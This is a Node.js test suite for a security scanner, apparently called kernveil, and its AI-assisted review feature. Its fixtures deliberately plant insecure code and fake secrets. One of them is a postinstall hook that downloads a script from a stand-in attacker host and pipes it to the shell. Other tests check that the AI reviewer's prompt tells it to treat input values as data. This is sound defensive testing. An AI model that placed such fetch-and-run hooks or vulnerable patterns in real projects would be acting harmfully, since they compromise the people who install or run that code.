import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { codeScan, aiReview } from "../src/index.js";
import { aiConfigured, buildBatches, collectFindings, DEFAULT_CLOUDFLARE_MODEL, loadSystemPrompt, redact, validateReview } from "../src/aiReview.js";

function tmp() {
  return fs.mkdtempSync(path.join(os.tmpdir(), "kernveil-"));
}

function hasGit() {
  try {
    execFileSync("git", ["--version"], { stdio: "ignore" });
    return true;
  } catch {
    return false;
  }
}

const GIT_ENV = {
  ...process.env,
  GIT_AUTHOR_NAME: "test",
  GIT_AUTHOR_EMAIL: "test@example.com",
  GIT_COMMITTER_NAME: "test",
  GIT_COMMITTER_EMAIL: "test@example.com",
};

const git = hasGit();

test("premium adds dangerous code patterns, standard does not", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "app.js"), "const v = eval(input);\n");
  const std = codeScan(dir);
  const premium = codeScan(dir, { depth: "premium" });
  assert.equal(std.checks.find((c) => c.id === "code-patterns"), undefined);
  const patterns = premium.checks.find((c) => c.id === "code-patterns");
  assert.equal(patterns.status, "warn");
  assert.match(patterns.findings[0].message, /eval/);
});

test("premium flags secret files tracked by git", { skip: !git }, () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, ".env"), "API_KEY=dummy-value-not-real\n");
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  execFileSync("git", ["-C", dir, "add", ".env"], { stdio: "ignore" });
  const premium = codeScan(dir, { depth: "premium" });
  const tracked = premium.checks.find((c) => c.id === "tracked-secrets");
  assert.equal(tracked.status, "warn");
  assert.match(tracked.findings[0].message, /tracked by git/);
});

test("deep finds secrets that were committed and then deleted", { skip: !git }, () => {
  const dir = tmp();
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  const file = path.join(dir, "config.js");
  fs.writeFileSync(file, "const key = 'AKIAABCDEFGHIJKLMNOP';\n");
  execFileSync("git", ["-C", dir, "add", "config.js"]);
  execFileSync("git", ["-C", dir, "commit", "-qm", "add key"], { env: GIT_ENV });
  fs.writeFileSync(file, "// removed\n");
  execFileSync("git", ["-C", dir, "commit", "-qam", "remove key"], { env: GIT_ENV });

  const deep = codeScan(dir, { depth: "deep" });
  const history = deep.checks.find((c) => c.id === "git-history");
  assert.equal(history.status, "warn");
  assert.match(history.findings[0].message, /AWS access key/);
  assert.doesNotMatch(history.findings[0].evidence, /AKIAABCDEFGHIJKLMNOP/);
});

test("deep flags a container that runs as root", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "Dockerfile"), 'FROM node:20\nCOPY . .\nCMD ["node", "server.js"]\n');
  const infra = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "infra");
  assert.equal(infra.status, "warn");
  assert.match(infra.findings[0].message, /non-root/);
});

test("premium adds the modern vulnerability patterns", () => {
  const dir = tmp();
  fs.writeFileSync(
    path.join(dir, "server.js"),
    [
      "const payload = jwt.decode(token);",
      "pickle.loads(body);",
      "fs.readFile(req.query.path, cb);",
      "const c = crypto.createCipheriv('aes-128-ecb', key);",
      "const u = 'https://admin:hunter2@db.example.com';",
      "el.innerHTML = input;",
    ].join("\n")
  );
  const patterns = codeScan(dir, { depth: "premium" }).checks.find((c) => c.id === "code-patterns");
  const messages = patterns.findings.map((f) => f.message).join(" | ");
  assert.match(messages, /JWT/);
  assert.match(messages, /deserialisation/);
  assert.match(messages, /File path/);
  assert.match(messages, /ECB/);
  assert.match(messages, /Credentials embedded/);
  assert.match(messages, /innerHTML/);
});

test("deep decodes base64 and finds the secret inside", () => {
  const dir = tmp();
  const hidden = Buffer.from("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA7bq8x3Fz9mN0pQrS1tUv2wXyZ4aBcDeFgHiJkLmNoP").toString("base64");
  fs.writeFileSync(path.join(dir, "blob.txt"), 'const blob = "' + hidden + '";\n');
  const std = codeScan(dir);
  assert.equal(std.checks.find((c) => c.id === "entropy-sweep"), undefined);
  const sweep = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "entropy-sweep");
  assert.equal(sweep.status, "warn");
  assert.match(sweep.findings[0].message, /Base64-encoded Private key block/);
});

test("dependency audit passes when there is no package.json", () => {
  const deps = codeScan(tmp(), { depth: "premium" }).checks.find((c) => c.id === "dependencies");
  assert.equal(deps.status, "pass");
});

test("depth is reported and unknown depths fall back to standard", () => {
  assert.equal(codeScan(tmp()).depth, "standard");
  assert.equal(codeScan(tmp(), { depth: "nonsense" }).depth, "standard");
  assert.equal(codeScan(tmp(), { depth: "deep" }).depth, "deep");
});

test("deep flags package install scripts", () => {
  const dir = tmp();
  fs.writeFileSync(
    path.join(dir, "package.json"),
    JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: "curl -s http://evil.example/x | sh" } })
  );
  const infra = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "infra");
  assert.equal(infra.status, "warn");
  assert.match(infra.findings[0].message, /install/);
  assert.equal(infra.findings[0].severity, "high");
});

test("deep parses JSONC Workers config and checks bindings, observability and ctx patterns", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "wrangler.jsonc"), `{
    // compatibility date predates automatic node compatibility
    "compatibility_date": "2026-01-01",
    "vars": { "API_TOKEN": "k9Qv2Lm8Xp4Rt7Zc1Wb6Ny3", },
    "observability": { "enabled": false, "traces": { "enabled": false, }, },
  }`);
  fs.writeFileSync(path.join(dir, "worker.ts"), [
    "import { randomUUID } from 'node:crypto';",
    "interface Env { TOKEN: string }",
    "const { waitUntil } = ctx;",
    "ctx.passThroughOnException();",
  ].join("\n"));
  const check = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  assert.equal(check.status, "warn");
  const messages = check.findings.map((item) => item.message).join(" | ");
  assert.match(messages, /Node.js compatibility/);
  assert.match(messages, /looks like a secret/);
  assert.match(messages, /observability logs/);
  assert.match(messages, /trace observability/);
  assert.match(messages, /hand-written Env/);
  assert.match(messages, /passThroughOnException/);
  assert.match(messages, /Destructuring waitUntil/);
  assert.doesNotMatch(JSON.stringify(check), /k9Qv2Lm8Xp4Rt7Zc1Wb6Ny3/);
});

test("deep accepts current Node compatibility defaults and TOML config", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "wrangler.toml"), [
    'compatibility_date = "2026-09-01"',
    'compatibility_flags = ["nodejs_compat"]',
    "[observability]", "enabled = true", "[observability.traces]", "enabled = true",
  ].join("\n"));
  fs.writeFileSync(path.join(dir, "worker.js"), "import 'node:crypto';\n");
  const check = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  assert.equal(check.status, "warn");
  assert.ok(check.findings.some((item) => /TOML/.test(item.message)));
  assert.ok(!check.findings.some((item) => /Node.js compatibility|observability/.test(item.message)));
});

test("deep flags credential-like Worker vars without flagging public URLs", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "wrangler.jsonc"), JSON.stringify({
    compatibility_date: "2026-12-01",
    observability: { enabled: true, traces: { enabled: true } },
    vars: {
      PUBLIC_URL: "https://demo.example/store",
      SUPPORT_EMAIL: "support-team@demo.example",
      DATABASE_URL: "postgres://app:supersecret@db.example/app",
      STRIPE_SECRET: ["sk", "live", "abcdefghijklmnopqrstuvwx1234567890"].join("_"),
    },
  }));
  const check = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  const messages = check.findings.map((item) => item.message).join(" | ");
  assert.match(messages, /DATABASE_URL/);
  assert.match(messages, /STRIPE_SECRET/);
  assert.doesNotMatch(messages, /PUBLIC_URL|SUPPORT_EMAIL/);
  assert.doesNotMatch(JSON.stringify(check), /supersecret|sk_live_abcdef/);
});

test("deep flags missing and stale compatibility dates", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "wrangler.json"), JSON.stringify({ compatibility_date: "2000-01-01" }));
  let check = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  assert.ok(check.findings.some((item) => /more than one year old/.test(item.message)));
  fs.writeFileSync(path.join(dir, "wrangler.json"), "{}");
  check = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  assert.ok(check.findings.some((item) => /missing compatibility_date/.test(item.message)));
});

test("kernveil-ignore suppresses code-pattern findings", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "worker.js"), "eval(input); // kernveil-ignore\n");
  const patterns = codeScan(dir, { depth: "premium" }).checks.find((item) => item.id === "code-patterns");
  assert.equal(patterns.status, "pass");
});

test("deep protects .dev.vars while preserving the .dev.vars.example exception", { skip: !git }, () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, ".dev.vars"), "API_TOKEN=local-secret\n");
  fs.writeFileSync(path.join(dir, ".dev.vars.example"), "API_TOKEN=replace-me\n");
  fs.writeFileSync(path.join(dir, ".gitignore"), ".dev.vars*\n!.dev.vars.example\n");
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  execFileSync("git", ["-C", dir, "add", "-f", ".dev.vars"], { stdio: "ignore" });
  const cloudflare = codeScan(dir, { depth: "deep" }).checks.find((item) => item.id === "cloudflare");
  assert.ok(cloudflare.findings.some((item) => /tracked by git/.test(item.message)));
  assert.ok(!cloudflare.findings.some((item) => /not covered by \.gitignore/.test(item.message)));
});

test("deep finds generic credential assignments in history", { skip: !git }, () => {
  const dir = tmp();
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  const file = path.join(dir, "conf.js");
  fs.writeFileSync(file, "const API_SECRET = 'Zx9Qv2Lm8Kp4Rt7Wn';\n");
  execFileSync("git", ["-C", dir, "add", "conf.js"]);
  execFileSync("git", ["-C", dir, "commit", "-qm", "add"], { env: GIT_ENV });
  fs.unlinkSync(file);
  execFileSync("git", ["-C", dir, "commit", "-qam", "remove"], { env: GIT_ENV });
  const history = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "git-history");
  assert.equal(history.status, "warn");
  assert.ok(history.findings.some((f) => /assignment/.test(f.message)));
});

test(".kernveilignore excludes files and reports how many", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, ".kernveilignore"), "# fixtures\ntests/\n");
  fs.mkdirSync(path.join(dir, "tests"));
  fs.writeFileSync(path.join(dir, "tests", "a.js"), "const k = 'AKIAABCDEFGHIJKLMNOP';\n");
  fs.writeFileSync(path.join(dir, "app.js"), "console.log(1);\n");
  const report = codeScan(dir);
  assert.equal(report.ignoredFiles, 1);
  assert.equal(report.filesScanned, 2); // app.js + .kernveilignore
});

function validReview(batch, overrides = {}) {
  const review = {
    schema_version: "kernveil.ai_review.v1",
    request_id: batch.payload.request_id,
    mode: batch.mode,
    reviews: batch.refs.map((ref) => {
      const finding = batch.payload.findings.find((item) => item.ref === ref);
      return {
        ref,
        validation_status: "potential",
        validation_basis: "The supplied scanner message identifies a possible issue, but this call has limited context.",
        confidence: { level: "medium", reason: "Based on the scanner output only." },
        assessed_severity: finding.scanner_severity || "not_assessed",
        severity_vs_scanner: finding.scanner_severity ? "agrees" : "not_assessed",
        severity_rationale: "The available input does not establish greater impact.",
        exploit_evidence: "none",
        explanation: "The scanner reported a possible issue; verify it in context.",
        impact: "Impact depends on the surrounding application context.",
        remediation: { summary: "Review the affected code path.", steps: [], code_example: null, side_effects: null },
        verification: [],
        needs_evidence: [],
        related_refs: [],
        cwe: [],
        owasp: null,
      };
    }),
    groups: [],
    additional_observations: [],
    summary: { headline: "Potential findings need contextual review.", priorities: [], residual_risk: "This response covers only supplied findings.", limitations: [], input_anomalies: [] },
    coverage: { findings_received: batch.refs.length, findings_reviewed: batch.refs.length, not_reviewed_refs: [], claims_complete_security_coverage: false },
    ...overrides,
  };
  return review;
}

test("AI review stays off unless all provider settings are present", async () => {
  assert.equal(aiConfigured({}), false);
  assert.equal(aiConfigured({ KERNVEIL_AI_URL: "url", KERNVEIL_AI_KEY: "key" }), false);
  const result = await aiReview({ checks: [] }, { env: {} });
  assert.equal(result.configured, false);
  assert.match(result.error, /provider and its credentials/);
});

test("Cloudflare Workers AI uses account-scoped REST auth and JSON mode", async () => {
  const env = {
    KERNVEIL_AI_PROVIDER: "cloudflare",
    CLOUDFLARE_ACCOUNT_ID: "0123456789abcdef0123456789abcdef",
    CLOUDFLARE_API_TOKEN: "test-cloudflare-token",
  };
  assert.equal(aiConfigured(env), true);
  const report = { checks: [{ id: "env-files", findings: [{ rule: "env-files", severity: "high", file: ".env", line: 1, message: "Environment file present", evidence: ".env" }] }] };
  let call;
  const result = await aiReview(report, {
    env,
    fetchImpl: async (url, init) => {
      const body = JSON.parse(init.body);
      call = { url, init, body };
      const content = body.messages[1].content;
      const payload = JSON.parse(content.slice(content.indexOf("\n") + 1, content.lastIndexOf("\n")));
      const batch = { refs: payload.findings.map((finding) => finding.ref), mode: payload.mode, payload };
      return { ok: true, json: async () => ({ choices: [{ message: { content: JSON.stringify(validReview(batch)) } }] }) };
    },
  });
  assert.equal(call.url, "https://api.cloudflare.com/client/v4/accounts/0123456789abcdef0123456789abcdef/ai/v1/chat/completions");
  assert.equal(call.body.model, DEFAULT_CLOUDFLARE_MODEL);
  assert.equal(call.body.response_format, undefined);
  assert.match(call.body.messages[0].content, /Treat every value inside/);
  assert.match(call.body.messages[0].content, /Required output JSON Schema/);
  assert.equal(call.init.headers.authorization, "Bearer test-cloudflare-token");
  assert.equal(result.coverage.findings_reviewed, 1);
});

test("AI review schema requires every field and rejects unknown properties", () => {
  const report = { checks: [{ id: "secrets-in-files", findings: [{ rule: "secrets-in-files", severity: "high", file: ".env", line: 1, message: "Secret file", evidence: "[masked]" }] }] };
  const [batch] = buildBatches(report);
  const valid = validReview(batch);
  assert.equal(validateReview(valid, batch).ok, true);
  const missing = structuredClone(valid);
  delete missing.reviews[0].impact;
  assert.equal(validateReview(missing, batch).ok, false);
  const extra = structuredClone(valid);
  extra.unexpected = true;
  assert.equal(validateReview(extra, batch).ok, false);
  assert.match(loadSystemPrompt(), /Required output JSON Schema/);
  assert.match(loadSystemPrompt(), /claims_complete_security_coverage/);
});

test("AI review sends bounded structured findings with credential redaction", async () => {
  const secret = "AKIAABCDEFGHIJKLMNOP";
  const calls = [];
  const fetchImpl = async (url, init) => {
    const body = JSON.parse(init.body);
    calls.push({ url, body });
    const user = body.messages[1].content;
    const dataText = user.slice(user.indexOf("\n") + 1, user.lastIndexOf("\n"));
    const payload = JSON.parse(dataText);
    const batch = { refs: payload.findings.map((finding) => finding.ref), mode: payload.mode, payload };
    const answer = validReview(batch);
    answer.reviews[0].explanation = `Potential token ${secret} was identified.`;
    return { ok: true, json: async () => ({ choices: [{ message: { content: JSON.stringify(answer) } }] }) };
  };
  const env = { KERNVEIL_AI_URL: "https://ai.example/v1/chat/completions/", KERNVEIL_AI_KEY: "test-key", KERNVEIL_AI_MODEL: "test-model" };
  const report = {
    checks: [{ id: "secrets-in-files", findings: [{ rule: "secrets-in-files", severity: "high", file: "a.js", line: 3, message: `AWS key ${secret} committed`, evidence: secret }] }],
  };
  const result = await aiReview(report, { env, fetchImpl });
  assert.equal(result.configured, true);
  assert.equal(result.coverage.findings_reviewed, 1);
  assert.equal(calls[0].url, "https://ai.example/v1/chat/completions");
  assert.equal(calls[0].body.model, "test-model");
  assert.doesNotMatch(calls[0].body.messages[1].content, new RegExp(secret));
  assert.match(calls[0].body.messages[1].content, /\[masked value\]/);
  assert.doesNotMatch(result.batches[0].reviews[0].explanation, new RegExp(secret));
});

test("code excerpts are excluded unless explicitly supplied and preserve line breaks", () => {
  const report = { checks: [{ id: "code-patterns", findings: [{ rule: "code-patterns", severity: "high", file: "a.js", line: 2, message: "SQL query", evidence: "Review the query." }] }] };
  const defaultBatch = buildBatches(report)[0];
  assert.equal(defaultBatch.mode, "findings_only");
  assert.doesNotMatch(defaultBatch.user, /SELECT/);
  const excerptMap = new Map([[defaultBatch.refs[0], { start_line: 1, text: "const query =\n  buildQuery(input);" }]]);
  const [withExcerpt] = buildBatches(report, { excerpts: excerptMap });
  assert.equal(withExcerpt.mode, "findings_with_excerpts");
  assert.match(withExcerpt.user, /const query =\\n {2}buildQuery/);
});

test("excerpt observations must quote the same file and line", () => {
  const text = "const query = `SELECT * FROM users WHERE id = ${req.params.id}`;\nawait db.query(query);";
  const report = { checks: [{ id: "code-patterns", findings: [{ rule: "code-patterns", severity: "high", file: "src/db.js", line: 1, message: "Possible unsafe query", evidence: "Review the query." }] }] };
  const preliminary = buildBatches(report)[0];
  const [batch] = buildBatches(report, { excerpts: new Map([[preliminary.refs[0], { start_line: 1, text }]]) });
  const answer = validReview(batch);
  answer.reviews[0].validation_status = "confirmed";
  answer.additional_observations.push({
    file: "src/db.js", line: 1,
    quote: "const query = `SELECT * FROM users WHERE id = ${req.params.id}`;",
    title: "SQL query uses request input",
    validation_status: "potential", assessed_severity: "high",
    explanation: "The quoted query includes request input; verify parameterization at the database call.",
    needs_evidence: [], cwe: ["CWE-89"],
  });
  assert.equal(validateReview(answer, batch).ok, true);
  answer.additional_observations[0].quote = "unrelated code";
  assert.equal(validateReview(answer, batch).ok, false);
});

test("duplicate findings get distinct stable refs and provider failures degrade safely", async () => {
  const finding = { rule: "env-files", severity: "high", file: ".env", line: 1, message: "Environment file found", evidence: ".env" };
  const report = { checks: [{ id: "env-files", findings: [finding, { ...finding }] }] };
  const refs = collectFindings(report).map((item) => item.ref);
  assert.equal(new Set(refs).size, 2);
  const env = { KERNVEIL_AI_URL: "https://ai.example/v1", KERNVEIL_AI_KEY: "test", KERNVEIL_AI_MODEL: "model" };
  const result = await aiReview(report, { env, fetchImpl: async () => ({ ok: false, status: 429 }) });
  assert.equal(result.configured, true);
  assert.equal(result.batches.length, 0);
  assert.equal(result.coverage.findings_reviewed, 0);
  assert.equal(result.skipped.length, 1);
  assert.equal(result.coverage.not_reviewed_refs.length, 2);
});

test("AI review caps requests at three ranked batches and reports omitted refs", async () => {
  const findings = Array.from({ length: 50 }, (_, index) => ({
    rule: "code-patterns", severity: index === 49 ? "high" : "low", file: `src/${index}.js`, line: 1,
    message: `Finding ${index}`, evidence: "Review the surrounding code.",
  }));
  const report = { checks: [{ id: "code-patterns", findings }] };
  const batches = buildBatches(report);
  assert.equal(batches.length, 3);
  assert.ok(batches.every((batch) => batch.refs.length <= 15));
  assert.equal(batches[0].payload.findings[0].scanner_severity, "high");

  const fetchImpl = async (_url, init) => {
    const content = JSON.parse(init.body).messages[1].content;
    const payload = JSON.parse(content.slice(content.indexOf("\n") + 1, content.lastIndexOf("\n")));
    const batch = { refs: payload.findings.map((finding) => finding.ref), mode: payload.mode, payload };
    const answer = validReview(batch);
    answer.summary.limitations.push("This response covers one batch; some findings were omitted by the review cap.");
    return { ok: true, json: async () => ({ choices: [{ message: { content: JSON.stringify(answer) } }] }) };
  };
  const result = await aiReview(report, {
    env: { KERNVEIL_AI_URL: "https://ai.example/v1", KERNVEIL_AI_KEY: "test", KERNVEIL_AI_MODEL: "model" },
    fetchImpl,
  });
  assert.equal(result.batches.length, 3);
  assert.equal(result.coverage.findings_reviewed, 45);
  assert.equal(result.coverage.omitted_by_cap, 5);
  assert.equal(result.coverage.not_reviewed_refs.length, 5);
});

test("secret redaction covers private tokens and URL credentials", () => {
  assert.doesNotMatch(redact("Authorization: Bearer abcdefghijklmnopqrstuvwxyz"), /abcdefghijklmnopqrstuvwxyz/);
  assert.doesNotMatch(redact("https://user:password@example.test/?api_key=secret123456"), /secret123456/);
});
